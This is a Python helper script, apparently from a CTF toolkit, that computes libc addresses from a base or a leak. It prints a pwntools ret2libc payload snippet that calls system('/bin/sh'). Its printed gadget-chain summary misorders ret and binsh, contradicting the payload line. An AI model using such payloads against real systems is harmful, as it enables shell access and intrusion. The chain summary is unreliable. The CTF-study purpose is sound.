#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc_helper.py — ret2libc 地址计算器（CTFkit · Pwn 扩展原创）

两种给定方式：
  --base 0x7ffff7a00000              已知 libc 基址
  --leak 0x7ffff7a6f6a0 --puts-off 0x80e50   用泄露函数实际地址 - 它在 libc 里的偏移反推基址
然后用基址 + 各符号偏移算绝对地址，并打印 pwntools 片段。

用法示例：
    python scripts/pwn/ret2libc_helper.py --leak 0x7f1234567890 --puts-off 0x80e50 --system 0x52290 --binsh 0x1b75aa --pop-rdi 0x2a3e5 --ret 0x2a3e6
    python scripts/pwn/ret2libc_helper.py --base 0x7f0000000000 --system 0x52290 --binsh 0x1b75aa
"""
import argparse
import json
import sys


def num(s):
    s = (s or "").strip()
    if not s:
        return None
    return int(s, 16) if s.lower().startswith("0x") else int(s, 0)


def main():
    ap = argparse.ArgumentParser(description="ret2libc 地址计算：基址（--base 或 --leak+--puts-off）+ 符号偏移 → 绝对地址 + pwntools 片段",
                                 epilog="示例: ret2libc_helper.py --base 0x7f0000000000 --system 0x52290 --binsh 0x1b75aa --pop-rdi 0x2a3e5")
    ap.add_argument("--base", default="", help="libc 基址（hex）")
    ap.add_argument("--leak", default="", help="泄露的库函数实际地址（如 puts 打印出来的）")
    ap.add_argument("--puts-off", default="", help="被泄露函数在 libc 里的偏移")
    ap.add_argument("--system", default="", help="system 在 libc 里的偏移（hex）")
    ap.add_argument("--binsh", default="", help="'/bin/sh' 字符串在 libc 里的偏移（hex）")
    ap.add_argument("--pop-rdi", default="", help="pop rdi; ret gadget 在 libc 里的偏移（hex）")
    ap.add_argument("--ret", default="", help="单 ret gadget 偏移（hex，栈对齐用）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    try:
        base = num(a.base)
        if base is None and a.leak and a.puts_off:
            base = num(a.leak) - num(a.puts_off)
        offs = {"system": num(a.system), "binsh": num(a.binsh), "pop_rdi": num(a.pop_rdi), "ret": num(a.ret)}
    except (ValueError, OverflowError) as e:
        msg = "数字解析失败：%s" % e
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return 2
    if base is None:
        msg = "需要 --base，或者同时给 --leak 与 --puts-off"
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return 2
    addrs = {k: (base + v if v is not None else None) for k, v in offs.items()}
    lines = ["[libc 基址] 0x%x" % base]
    for k in ("system", "binsh", "pop_rdi", "ret"):
        if offs[k] is not None:
            lines.append("  %-8s 偏移 0x%-8x → 绝对地址 0x%x" % (k, offs[k], addrs[k]))
    if addrs["system"] and addrs["binsh"]:
        chain = ["pop_rdi(0x%x)" % addrs["pop_rdi"]] if addrs["pop_rdi"] else []
        if addrs["ret"]:
            chain.append("ret(0x%x)" % addrs["ret"])
        chain += ["binsh(0x%x)" % addrs["binsh"], "system(0x%x)" % addrs["system"]]
        lines.append("[64 位 ret2libc 链] " + " → ".join(chain) + "（弹出 rdi=/bin/sh 后调 system；ret 用来对齐 16 字节栈）")
        lines.append("[pwntools 片段]")
        lines.append("    from pwn import *")
        lines.append("    libc_base = 0x%x" % base)
        if addrs["pop_rdi"]:
            lines.append("    pop_rdi = libc_base + 0x%x" % offs["pop_rdi"])
        if addrs["ret"]:
            lines.append("    ret = libc_base + 0x%x" % offs["ret"])
        lines.append("    system = libc_base + 0x%x" % offs["system"])
        lines.append("    binsh = libc_base + 0x%x" % offs["binsh"])
        lines.append("    payload = b'A' * offset + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)")
    payload = {"ok": True, "base": base, "offsets": offs, "addresses": addrs}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(lines))
    return 0


if __name__ == "__main__":
    sys.exit(main())